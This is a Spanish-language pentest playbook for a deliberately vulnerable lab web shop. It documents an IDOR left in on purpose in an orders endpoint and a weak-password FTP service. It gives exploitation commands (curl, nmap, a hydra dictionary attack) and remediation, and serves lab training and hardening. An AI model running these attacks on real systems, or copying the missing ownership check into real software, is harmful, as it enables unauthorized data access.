# Playbook de Seguridad — Ammu-Nation

**Tipo de documento:** Playbook de pruebas de penetración (entorno controlado / académico)
**Alcance:** Aplicación web Ammu-Nation desplegada en Ubuntu Server (VM de laboratorio) mediante `deploy.sh`
**Uso exclusivo:** Entorno aislado de laboratorio, bridged/host-only. No usar contra sistemas productivos ni sin autorización.
**Verificado contra:** `README.md`, `app.py`, `deploy.sh`, `compose.yaml` del repositorio.

---

## 1. Objetivo

Este playbook documenta:
- Los requisitos de software/herramientas usados para construir, desplegar y auditar Ammu-Nation.
- La infraestructura, topología de red y controles de endurecimiento del laboratorio.
- La descripción técnica de las dos vulnerabilidades controladas implementadas.
- Los pasos reproducibles para explotar cada vulnerabilidad y demostrar impacto real (PoC), verificados línea por línea contra el código fuente.

---

## 2. Requisitos y herramientas utilizadas

### 2.1 Desarrollo y aplicación
| Componente | Versión / detalle |
| :--- | :--- |
| Python | 3.12+ |
| Flask | 3.1.0 |
| Gunicorn | 1 worker, 4 threads (`--workers 1 --threads 4`) |
| PyMySQL | 1.1.1 |
| Werkzeug | hash `pbkdf2:sha256` |
| python-dotenv | 1.0.1 |
| cryptography | 44.0.0 |
| HTML5 / CSS3 / JavaScript nativo | ES Modules (`web/src/`). **Sin frameworks ni plugins de frontend** (no React/Vue/Angular, no bundlers, no dependencias de `npm` para la UI): todo el DOM se maneja con JS nativo. |

### 2.2 Infraestructura y servicios
| Componente | Rol |
| :--- | :--- |
| MySQL 8.4 (Docker) | Base de datos `ammunation_db`. Puerto publicado **solo en loopback** (ver nota de puertos en §3.1) |
| Nginx | Proxy inverso, TLS autofirmado (OpenSSL), *rate limiting*, cabeceras de seguridad |
| Systemd (`ammunation.service`) | Gestión del proceso Gunicorn |
| UFW | Firewall perimetral |
| vsftpd | Servicio FTP (puerto `2121/tcp`, PASV `40000-40010/tcp`) |
| Docker / docker-compose-v2 | Orquestación de MySQL |

### 2.3 Herramientas de plataforma y auditoría (pentester)
| Herramienta | Uso en este playbook |
| :--- | :--- |
| Hipervisor (VirtualBox / VMware Workstation) | Crear y correr la VM de laboratorio (Ubuntu Server 22.04/24.04 LTS) en red Bridged/Host-Only |
| Git / GitHub | Clonar el repositorio del proyecto en la VM (`git clone ...`) y versionar este playbook |
| `nmap` | Reconocimiento de puertos abiertos |
| `curl` / navegador | Inspección de `/robots.txt`, llamadas a la API REST |
| Burp Suite (+ extensión **FoxyProxy** en el navegador) | Interceptar y manipular peticiones autenticadas (IDOR) |
| Postman (alternativa a Burp) | Manipulación de peticiones autenticadas |
| `jq` | Formatear/leer las respuestas JSON de la API de forma legible |
| `hydra` (o `medusa`) | Ataque de diccionario contra `vsftpd` |
| Diccionario `rockyou.txt` | Lista de contraseñas comunes |
| Cliente FTP (`ftp`, `lftp`, FileZilla) | Conexión y exfiltración de archivos tras el ataque de diccionario |
| OpenSSL | Generación del certificado TLS autofirmado en el servidor (ya incluido en `deploy.sh`); también útil para inspeccionar el certificado desde el cliente (`openssl s_client`) |

### 2.4 Entorno de laboratorio
- Máquina virtual: Ubuntu Server 22.04/24.04 LTS, 2 vCPU, 2 GB RAM, 20 GB disco.
- Adaptador de red en modo **Bridged** o **Host-Only**.
- Máquina atacante: Kali Linux (u otra distro con `nmap`/`hydra`/Burp), en la misma red del laboratorio.

---

## 3. Infraestructura

```mermaid
flowchart LR
    Cliente["Cliente / Navegador"] -->|"HTTPS 443<br/>HTTP 80 -> 301"| Nginx["Nginx Proxy Inverso<br/>TLS + Rate Limit + Headers"]
    Atacante["Máquina atacante<br/>(nmap, hydra, Burp)"] -.->|"FTP 2121/tcp<br/>+ PASV 40000-40010"| vsftpd["vsftpd<br/>/var/ftp/suministros/boveda"]
    Atacante -->|"HTTPS 443<br/>(sesión autenticada)"| Nginx
    Nginx -->|"HTTP 127.0.0.1:5000"| Gunicorn["Gunicorn + Flask (app.py)"]
    Gunicorn -->|"TCP 127.0.0.1:3306"| MySQL[("MySQL 8.4<br/>ammunation_db")]
```

> Diagrama editable disponible en `docs/diagramas/ammunation_arch.drawio` (ver también el diagrama ampliado con zonas de confianza y anotaciones de vulnerabilidad).

### 3.1 Puertos y nota de consistencia MySQL

| Puerto | Servicio | Visibilidad externa |
| :--- | :--- | :--- |
| 80/tcp | Nginx HTTP → redirige a HTTPS | Abierto |
| 443/tcp | Nginx HTTPS (app web) | Abierto |
| 2121/tcp | vsftpd | Abierto |
| 40000-40010/tcp | FTP pasivo | Solo activo durante transferencias |
| 22/tcp | SSH | `ufw deny 22/tcp` (cerrado/filtrado hacia afuera) |

**Puerto de MySQL (aclaración verificada contra el código):** `compose.yaml` publica MySQL como `127.0.0.1:${MYSQL_PORT:-3307}:3306`, es decir, usa `3307` **solo si la variable `MYSQL_PORT` no está definida**. En el despliegue real del laboratorio, `deploy.sh` genera el archivo `.env` con `MYSQL_PORT=3306` de forma explícita antes de levantar el contenedor (`docker compose --env-file .env up -d --wait`). Por lo tanto:
- **Servidor de laboratorio (vía `deploy.sh`):** MySQL en loopback **`127.0.0.1:3306`**. Este es el valor que usa este playbook en adelante.
- **Entorno de desarrollo local** (sección 4 del README, sin `deploy.sh`, con `docker compose up -d mysql` directo): si no se define `MYSQL_PORT` en `.env`, cae al valor por defecto de `compose.yaml`, **`3307`**.

Ambos puertos están enlazados únicamente a `127.0.0.1`, por lo que en ningún caso son alcanzables desde la máquina atacante externa; se documentan aquí solo por trazabilidad.

### 3.2 Controles de endurecimiento activos (contexto de por qué los vectores viables son IDOR y FTP)

Verificado en `app.py` y `deploy.sh`, el resto de la superficie de ataque está deliberadamente reforzada:

- **CSRF / origen de peticiones** (`app.py`, `validate_origin`, línea 115): en toda petición `POST`/`PATCH`/`DELETE` a `/api/*`, si el cliente envía cabecera `Origin` o `Referer`, se valida que su `host` coincida con el del servidor (403 si no coincide); además se exige `Content-Type: application/json` con un body JSON válido. Como `curl` no envía `Origin`/`Referer` por defecto, la validación de origen se omite automáticamente y **solo es obligatorio el header `Content-Type: application/json`** — por eso los comandos `curl` de este playbook no necesitan `-H "Origin: ..."`.
- **Cookies de sesión:** `SESSION_COOKIE_SECURE=1` se fija explícitamente en `.env` por `deploy.sh`. (El resto de atributos de cookie —`HttpOnly`, `SameSite=Strict`— se configuran en `config.py`, archivo no incluido en esta revisión; se documentan tal como los describe el README y quedan pendientes de verificación directa.)
- **Rate limiting en dos capas:**
  - Nginx (`deploy.sh`, `limit_req_zone`): `5r/m` con `burst=5` sobre `/api/login` y `/api/register`.
  - Aplicación (`app.py`): límite en memoria de `MAX_AUTH_ATTEMPTS = 5` intentos/60s por IP+usuario y `MAX_ACCOUNT_ATTEMPTS = 10` intentos/60s por cuenta, con mitigación de *timing attack* (hash dummy cuando el usuario no existe).
  - **Importante:** este rate limiting cubre únicamente `/api/login` y `/api/register`. El servicio FTP (`vsftpd`) no comparte ningún mecanismo de limitación con la aplicación web (solo tiene `max_clients=20` y `max_per_ip=10` a nivel de conexiones concurrentes), por lo que un ataque de diccionario contra el FTP no se ve frenado por estos controles.
- **CSP (`Content-Security-Policy`):** por defecto `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'`; para imágenes SVG servidas desde `/static/armas/` se aplica una política más estricta (`default-src 'none'; style-src 'unsafe-inline'; sandbox`) para neutralizar XSS vía SVG.
- **Validación de *magic bytes* en carga de imágenes** (`app.py`, función de creación de productos): solo acepta PNG/JPG/WebP, verifica la firma binaria real del archivo (no solo la extensión/`Content-Type` declarado) y limita el tamaño a 4 MB.
- **Endurecimiento SSH:** `PermitRootLogin no`, `DebianBanner no`, y `DenyUsers suministros` en `/etc/ssh/sshd_config` (bloquea explícitamente que la cuenta de servicio FTP pueda autenticarse por SSH aunque alguien obtenga su contraseña).

Con estos controles activos, los únicos vectores viables en este laboratorio son los dos documentados a continuación: un fallo de autorización a nivel de aplicación (IDOR) y un servicio de infraestructura expuesto con credenciales débiles (FTP).

---

## Preparación previa

Antes de ejecutar cualquiera de los dos PoCs:

1. **Desplegar el servidor** desde la VM de laboratorio (con privilegios de administrador):
   ```bash
   git clone <URL_DEL_REPOSITORIO>
   cd Ammu-nation
   chmod +x deploy.sh
   sudo ./deploy.sh
   ```
   Al finalizar, el script imprime la IP detectada y las credenciales iniciales (ver README, sección 5).

2. **Verificar conectividad desde la máquina atacante** antes de iniciar cualquier prueba:
   ```bash
   curl -kI https://<IP_SERVIDOR>
   ```
   Se espera una respuesta `HTTP/2 200` (o `301`→`200` si se consulta primero el puerto 80). El flag `-k` es necesario porque el certificado TLS es autofirmado.

---

## 4. Vulnerabilidad 1 — IDOR en consulta de facturas

### 4.1 Clasificación
- **Tipo:** Insecure Direct Object Reference (IDOR)
- **Capa:** Aplicación (API REST)
- **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Endpoint afectado:** `GET /api/orders/<number>`
- **Función vulnerable:** `get_order(number)` en `app.py` (línea 616)

### 4.2 Causa raíz

```python
@app.get("/api/orders/<number>")
def get_order(number):
    user = current_user()
    if not user:
        return fail("Inicia sesión para continuar.", 401)

    # VULNERABILIDAD CONTROLADA (IDOR):
    # Se consulta la factura únicamente por su número/código,
    # omitiendo deliberadamente la validación 'AND comprador_id = user["id"]'.
    orders = order_views("f.numero_factura = %s", (number,), require_checkout_key=False)
    if not orders:
        return fail("Factura no encontrada.", 404)
    return jsonify(order=orders[0])
```

El endpoint exige sesión activa, pero no filtra por `comprador_id`. Además, al llamar `order_views(..., require_checkout_key=False)`, este endpoint también puede devolver facturas **sin `clave_checkout`** (facturas "legadas", según el comentario del propio código) que ni siquiera son visibles a través de `GET /api/orders` (ese endpoint sí exige `clave_checkout IS NOT NULL` por defecto). Es decir, el IDOR expone un conjunto de datos más amplio que el que un usuario normal puede ver incluso de su propia cuenta.

**Nota importante sobre el identificador — corrección respecto a versiones anteriores de este playbook:** el número de factura **no es secuencial**. Se genera así (`app.py`, función `create_order`, línea 404):
```python
number, status = f"AN-{uuid4().hex[:16].upper()}", 201
```
Es decir, `AN-` seguido de 16 caracteres hexadecimales (64 bits de aleatoriedad), por ejemplo `AN-7F3C9A1B2E4D5F06`. **No se puede enumerar incrementando un contador** (`INV-2026-0001`, `0002`...) como se sugería antes — ese formato no existe en el código. El vector real no es "adivinar" el identificador, sino que **cualquier cuenta autenticada con rol `comprador` que llegue a conocer el número de factura de un tercero por cualquier vía (un enlace compartido, una captura de pantalla, un ticket de soporte, u otra cuenta con visibilidad legítima como `vendedor`/`administrador`) puede leer la factura completa sin que el servidor valide la propiedad.** Este playbook reproduce ese escenario de forma controlada: usamos una segunda sesión legítima (`comprador2`) únicamente para obtener su propio número de factura real (como lo haría, por ejemplo, un ticket de soporte o una comunicación interna), y luego demostramos el acceso indebido desde `comprador1`.

### 4.3 Pasos de explotación (PoC)

**Precondición:** cuentas de prueba `comprador1` / `Comprador2026!` y `comprador2` / `Comprador2026!` ya existen (ver sección 5 del README). Se recomienda tener instalado `jq` para legibilidad.

1. **Iniciar sesión como `comprador1`** y capturar la cookie de sesión. (Verificado: no hace falta cabecera `Origin`, basta con `Content-Type: application/json`; ver §3.2.)
   ```bash
   curl -sk -c cookies_c1.txt -X POST https://<IP_SERVIDOR>/api/login \
     -H "Content-Type: application/json" \
     -d '{"username":"comprador1","password":"Comprador2026!"}' | jq
   ```

2. **Generar una factura propia para `comprador1`** (opcional, para tener un punto de comparación) usando el flujo normal de checkout de la aplicación web, o confirmar sus pedidos existentes:
   ```bash
   curl -sk -b cookies_c1.txt https://<IP_SERVIDOR>/api/orders | jq
   ```

3. **Obtener el número de factura real de `comprador2`** (en esta PoC, iniciando sesión por separado como `comprador2` para representar el escenario en que el atacante conoció ese número por otro medio):
   ```bash
   curl -sk -c cookies_c2.txt -X POST https://<IP_SERVIDOR>/api/login \
     -H "Content-Type: application/json" \
     -d '{"username":"comprador2","password":"Comprador2026!"}' | jq

   curl -sk -b cookies_c2.txt https://<IP_SERVIDOR>/api/orders | jq -r '.orders[0].id'
   # Ejemplo de salida: AN-7F3C9A1B2E4D5F06
   ```

4. **Explotar el IDOR:** con la cookie de `comprador1` (que NO tiene relación con esa factura), solicitar directamente el número obtenido en el paso anterior:
   ```bash
   curl -sk -b cookies_c1.txt https://<IP_SERVIDOR>/api/orders/AN-7F3C9A1B2E4D5F06 | jq
   ```

5. **Verificar el impacto:** la respuesta debe mostrar `buyer`/`buyerEmail`/`shippingAddress` y los productos de **`comprador2`**, pese a estar autenticado como `comprador1`. Esto confirma la fuga de datos horizontal entre cuentas (information disclosure / horizontal privilege escalation).

#### Salida esperada

```json
{
  "order": {
    "id": "AN-7F3C9A1B2E4D5F06",
    "date": 1795622400000,
    "status": "Confirmado",
    "buyer": "comprador2",
    "buyerEmail": "comprador2@ammunation.com",
    "shippingAddress": "Entrega digital simulada",
    "currency": "USD",
    "lines": [
      { "id": "vandal-valorant", "name": "Vandal", "price": 350.00, "quantity": 2 },
      { "id": "carabina-especial", "name": "Carabina especial", "price": 240.00, "quantity": 1 }
    ]
  }
}
```
*(Valores de ejemplo ilustrativos con el formato real de respuesta del endpoint; los montos concretos dependerán de los precios vigentes en el catálogo de la base de datos.)*

### 4.4 Impacto
- Divulgación de información personal (PII): nombre de usuario, correo, dirección de envío.
- Divulgación de información comercial: productos comprados, montos, estado del pedido.
- Exposición adicional de facturas "legadas" sin `clave_checkout`, normalmente invisibles incluso para su propio dueño vía `GET /api/orders`.
- Violación de confidencialidad entre clientes (rotura del control de acceso horizontal).

### 4.5 Remediación
- Añadir `AND f.comprador_id = %s` (con el `id` de la sesión) en la consulta de `get_order`, o verificar la propiedad explícitamente antes de responder, igual que ya hace `list_orders` para el rol `customer`.
- Decidir deliberadamente si las facturas legadas (`clave_checkout IS NULL`) deben ser accesibles por API y, si no, excluirlas también en este endpoint.
- Agregar pruebas automatizadas (`tests/test_api.py`) que verifiquen 403/404 al intentar acceder a facturas ajenas con una cuenta `comprador`.

---

## 5. Vulnerabilidad 2 — Servicio FTP expuesto con credenciales débiles

### 5.1 Clasificación
- **Tipo:** Exposición de servicio innecesario + credenciales débiles + fuga de información (information leakage)
- **Capa:** Servidor / infraestructura
- **CWE:** CWE-1391 (Use of Weak Credentials) + CWE-200 (Information Exposure)
- **Ubicación:** `app.py` (`GET /robots.txt`, línea 163) y `deploy.sh` (sección `[6/8]`, configuración de `vsftpd`)

### 5.2 Causa raíz
1. `/robots.txt` contiene un comentario operativo que revela el nombre de la cuenta de servicio (`app.py`, línea 168):
   ```
   User-agent: *
   Disallow: /api/admin/
   # Logística interna: usar cuenta 'suministros' para sincronización de manifiestos.
   ```
2. `vsftpd` (`deploy.sh`) escucha en `2121/tcp` (puerto permitido en UFW), con la cuenta `suministros` y contraseña `losers1` (presente en diccionarios comunes como `rockyou.txt`).
3. **Chroot confirmado:** la configuración `chroot_local_user=YES` junto con `local_root=/var/ftp/suministros/boveda` hace que, al autenticarse, el usuario `suministros` quede enjaulado **directamente dentro de la bóveda** (que la sesión FTP muestra como `/`), no en su home ni en un directorio superior desde el cual haya que navegar con `cd`.

### 5.3 Pasos de explotación (PoC)

1. **Reconocimiento inicial — revisar `robots.txt`:**
   ```bash
   curl -sk https://<IP_SERVIDOR>/robots.txt
   ```
   Se obtiene la pista del usuario `suministros`.

2. **Escaneo de puertos con `nmap`** para confirmar el servicio FTP:
   ```bash
   nmap -p- -sV <IP_SERVIDOR>
   ```
   Se debe observar `2121/tcp open ftp (vsftpd)`.

3. **Ataque de diccionario contra el FTP con `hydra`**, usando el usuario filtrado y una wordlist común. (Recordatorio de §3.2: este servicio no comparte rate limiting con la aplicación web, por lo que el ataque no se ve frenado por los controles de `/api/login`.)
   ```bash
   hydra -l suministros -P /usr/share/wordlists/rockyou.txt \
     -s 2121 ftp://<IP_SERVIDOR> -t 4
   ```
   El ataque debe encontrar la contraseña `losers1` en tiempo razonable, ya que es una entrada típica de `rockyou.txt`.

4. **Conexión autenticada por FTP:**
   ```bash
   ftp -p <IP_SERVIDOR> 2121
   # Usuario: suministros
   # Contraseña: losers1
   ```

5. **Listar y descargar el archivo sensible.** Al ser `/var/ftp/suministros/boveda` la raíz del chroot, el archivo está en la raíz de la sesión FTP — **no hace falta `cd boveda`** (si se intenta, el servidor responderá `550 Failed to change directory` porque ese subdirectorio no existe dentro del propio chroot):
   ```
   ftp> ls
   proveedores_confidencial.json
   ftp> get proveedores_confidencial.json
   ```

6. **Verificar impacto:** el archivo descargado contiene información sensible de proveedores y códigos de acceso, confirmando la exfiltración de datos confidenciales mediante un servicio periférico mal asegurado.

#### Salida esperada

Contenido real que genera `deploy.sh` en `proveedores_confidencial.json` (estructura verificada contra el script; los datos son ficticios/temáticos del laboratorio):

```json
{
  "clasificacion": "CONFIDENCIAL - USO EXCLUSIVO LOGISTICA AMMU-NATION",
  "sucursal": "Ammu-Nation #01 - Pillbox Hill, Los Santos",
  "ultima_actualizacion": "2026-11-15T04:30:00Z",
  "cuenta_ftp_asignada": "suministros",
  "proveedores_autorizados": [
    {
      "codigo_proveedor": "PRV-LS-089",
      "empresa": "Merryweather Defense Logistics Inc.",
      "contacto_enlace": "phil.cassidy@merryweather-ls.example",
      "bodega_origen": "Terminal Portuaria Elysian Island - Hangar 4B",
      "codigo_acceso_bodega": "MW-8841-ALPHA",
      "lotes_activos": ["Carabina Especial MK2", "Chaleco Balistico Nivel III", "Vandal Prime Ed."]
    },
    {
      "codigo_proveedor": "PRV-BC-014",
      "empresa": "Blaine County Munitions & Tactical",
      "contacto_enlace": "cletus.ewing@blainemunitions.example",
      "bodega_origen": "Aerodromo de Sandy Shores - Deposito Norte",
      "codigo_acceso_bodega": "BC-9920-DELTA",
      "lotes_activos": ["Pistola Heavy 9mm", "Escopeta Tactica 12G", "Phantom Recon Ed."]
    }
  ],
  "nota_auditoria": "Repositorio interno de manifiestos de proveedores sincronizado por FTP."
}
```

### 5.4 Impacto
- Acceso no autorizado a un servicio de infraestructura mediante fuerza bruta de credenciales.
- Exfiltración de información confidencial de proveedores y **códigos de acceso a bodegas físicas** (`codigo_acceso_bodega`).
- Demuestra cómo un servicio "secundario" (FTP) puede convertirse en vector de compromiso aunque la aplicación web esté bien protegida.

### 5.5 Remediación
- Eliminar la pista de la cuenta de servicio en `/robots.txt`.
- No exponer servicios FTP innecesarios a la red; si se requiere, restringir por IP/VPN y usar SFTP/FTPS.
- Forzar contraseñas robustas y rotación periódica; bloquear cuentas tras intentos fallidos (ej. `fail2ban` sobre los logs de `vsftpd`, ya que este servicio no tiene rate limiting propio como sí lo tiene `/api/login`).
- Monitorizar intentos de autenticación repetidos (alertas de fuerza bruta).
- No almacenar información sensible en texto plano accesible vía una cuenta de servicio compartida.

---

## 6. Evidencias

Plantilla para completar al ejecutar cada PoC. Guardar las capturas en `docs/evidencias/` del repositorio y enlazarlas aquí:

### 6.1 Vulnerabilidad 1 — IDOR

- **Captura 1 — Login y sesión propia de `comprador1`:**
  `![Login comprador1](docs/evidencias/idor-01-login.png)`

- **Captura 2 — Número de factura real obtenido de `comprador2`:**
  `![Factura comprador2](docs/evidencias/idor-02-factura-comprador2.png)`

- **Captura 3 — Explotación: `comprador1` accediendo a la factura de `comprador2`:**
  `![Explotación IDOR](docs/evidencias/idor-03-explotacion.png)`

### 6.2 Vulnerabilidad 2 — FTP expuesto

- **Captura 1 — `robots.txt` revelando la cuenta de servicio:**
  `![robots.txt](docs/evidencias/ftp-01-robots.png)`

- **Captura 2 — Escaneo `nmap` mostrando el puerto 2121 abierto:**
  `![nmap](docs/evidencias/ftp-02-nmap.png)`

- **Captura 3 — Salida de `hydra` con la contraseña encontrada:**
  `![hydra](docs/evidencias/ftp-03-hydra.png)`

- **Captura 4 — Sesión FTP y descarga de `proveedores_confidencial.json`:**
  `![FTP download](docs/evidencias/ftp-04-descarga.png)`

> Reemplazar cada ruta por la imagen real una vez ejecutado el PoC en la VM de laboratorio. Si el archivo aún no existe, dejar el marcador tal cual para que quede visible en la revisión de Pull Request qué evidencia falta.

---

## 7. Conclusiones

Ammu-Nation es un entorno de laboratorio diseñado para practicar dos escenarios comunes en auditorías reales:
1. Fallos de control de acceso a nivel de aplicación (IDOR), incluso cuando el identificador no es trivialmente adivinable — el problema de fondo es la ausencia de verificación de propiedad, no la previsibilidad del ID.
2. Debilidades de infraestructura por exposición de servicios innecesarios y credenciales débiles, no mitigadas por los controles de la aplicación web (rate limiting, CSRF, CSP), que sí están correctamente implementados para el resto de la superficie.

Ambas vulnerabilidades cuentan con remediación documentada y pueden usarse como caso de estudio para comparar el "antes" (vulnerable) y el "después" (corregido) en un ejercicio de hardening.
